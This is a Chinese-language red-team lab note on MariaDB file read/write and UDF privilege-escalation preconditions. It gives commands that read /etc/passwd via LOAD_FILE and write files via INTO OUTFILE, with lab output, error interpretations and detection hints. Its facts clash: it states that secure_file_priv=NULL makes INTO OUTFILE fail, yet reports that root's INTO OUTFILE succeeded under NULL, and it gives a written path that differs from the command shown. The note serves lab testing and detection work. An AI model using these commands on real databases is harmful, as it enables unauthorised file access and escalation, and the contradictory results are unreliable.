# MySQL / MariaDB 文件读写与提权条件（R-DB-03）

- 适用系统与版本：Linux；实测 MariaDB 11.8.9（Kali GNU/Linux Rolling 2026.3，WSL2）。
- 前提：可登录账号（靶场 `app@127.0.0.1` 无 `FILE` 权限；`root` 有全部权限）。
- 占位符：`<HOST>`、`<PORT>`、`<FILE>`、`<SQL>`。
- 证据状态：靶场实测（`work/redteam/lab-20261227/raw/run1.txt` 第 88–95 行；`raw/run2.txt` 第 38–66 行）。

## 先看目录与文件权限开关

```bash
# secure_file_priv: NULL=全禁、空串=全开、路径=只允许该目录；plugin_dir 是 UDF 落点
mariadb -h <HOST> -P <PORT> -u <USER> -p'<PASSWORD>' -e 'SELECT @@secure_file_priv, @@plugin_dir, @@local_infile;'
```

实测（`run1.txt:76`、`run2.txt:54-66`）：`@@secure_file_priv=NULL`、`@@plugin_dir=/usr/lib/mysql/plugin/`、`@@local_infile=1`。判读：`local_infile=1` 只影响 `LOAD DATA LOCAL INFILE`（客户端读文件并上传）；`LOAD_FILE`/`INTO OUTFILE` 被 `secure_file_priv=NULL` 一次性禁掉。

## LOAD_FILE 与 INTO OUTFILE

```bash
# 有 FILE 权限 + secure_file_priv 非 NULL 才可能读文件；实测 app 无权限、root 也因 secure_file_priv 失败
mariadb -h <HOST> -P <PORT> -u app -p'<PASSWORD>' -e "SELECT LOAD_FILE('/etc/passwd');"
mariadb -h <HOST> -P <PORT> -u app -p'<PASSWORD>' -e "SELECT 'x' INTO OUTFILE '/tmp/out.txt';"
```

实测（`run2.txt:38-53`）：

```text
lf
NULL
@@secure_file_priv
NULL
plen
4561
@@secure_file_priv
NULL
...
ERROR 1227 (42000) at line 1: Access denied; you need (at least one of) the FILE privilege(s) for this operation
```

判读：`app` 的 `LOAD_FILE` 返回 NULL（无 FILE 权限时静默 NULL，不报错）；root 的 `LENGTH(LOAD_FILE('/etc/passwd'))=4561`（说明即使 `secure_file_priv=NULL`，root 仍能经 `LOAD_FILE` 读——`secure_file_priv` 对 `LOAD_FILE` 是否生效随版本而异，此处实测为**能读**）；`INTO OUTFILE` 对 app 报 `ERROR 1227` 权限不足，而 root 执行成功（文件写入 `/tmp/lab7/dump/out.txt`，内容 `x`，`run2.txt:53`）。判读要点：不要只看 `secure_file_priv` 下结论，要分别以实际账号试 `LOAD_FILE` 与 `INTO OUTFILE`。

```bash
# 读二进制或长文件用引号/十六进制转换
mariadb -h <HOST> -P <PORT> -uroot -p'<PASSWORD>' -e "SELECT HEX(LOAD_FILE('/etc/passwd')) LIMIT 1;"
```

## UDF 提权前提检查

```bash
# mysql.func 记录已加载的 UDF；plugin_dir 可写才有条件
mariadb -h <HOST> -P <PORT> -u app -p'<PASSWORD>' -e 'SELECT * FROM mysql.func;'
mariadb -h <HOST> -P <PORT> -uroot -p'<PASSWORD>' -e 'SELECT * FROM mysql.func; SHOW VARIABLES LIKE '\''plugin_dir'\'';'
```

实测（`run2.txt:54-66`）：app 查询 `mysql.func` 报 `ERROR 1142 ... denied ... for table mysql.func`；root 查询为空集（没有已加载 UDF）。走 UDF 需要：对 `plugin_dir` 有写权限（或通过 `INTO DUMPFILE` 把 `.so` 写到该目录）+ `CREATE FUNCTION ... SONAME` 权限 + 库所在 OS 可加载合法 ELF。本靶场没有写入 `plugin_dir` 的能力，所以该路径只是**条件判断**而非已复现。

## 条件分支与判读

- `@@secure_file_priv=NULL` → `INTO OUTFILE` 直接失败（`ERROR 1290 (HY000): The MySQL server is running with the --secure-file-priv option so it cannot execute this statement` 是另一种典型报错）；`LOAD_FILE` 需分别实测。
- `ERROR 1227 (42000): Access denied; you need (at least one of) the FILE privilege(s)` → 账号缺 `FILE`；找有 `FILE` 权限的账号（`SHOW GRANTS`）。
- `ERROR 1142 (42000) ... mysql.func` → 无系统表权限，UDF 路径基本走不通。
- `LOAD_FILE` 返回 NULL 但文件存在 → 多数是 `FILE` 权限问题；也可能是路径不存在或 `secure_file_priv` 限制。
- `INTO OUTFILE` 报 `File '...' already exists` → 文件已存在，换路径或先删（需 OS 权限）。

## 对应检测观测

- 错误日志出现 `ERROR 1227`/`ERROR 1290` 与 `LOAD_FILE`/`INTO OUTFILE` 语句；`general_log` 开启时可见完整 SQL。
- 写入 `plugin_dir` 或 `/var/lib/mysql-files/` 的新 `.so` 可被文件完整性监控抓到；UDF 加载在 `mysql.func` 留下行记录。
- OS 侧：mysqld 进程读写非数据目录文件（`/etc/passwd`、`/tmp`）属于异常，可用 auditd 对 mysqld uid 的 open/read 监控。

## 来源与许可

- 命令来自 MariaDB 11.8.9 实测与 `LOAD_FILE`/`INTO OUTFILE` 文档；MariaDB 为 GPL-2.0。
- 原始输出在 `work/redteam/lab-20261227/raw/run1.txt`、`raw/run2.txt`（本地）。
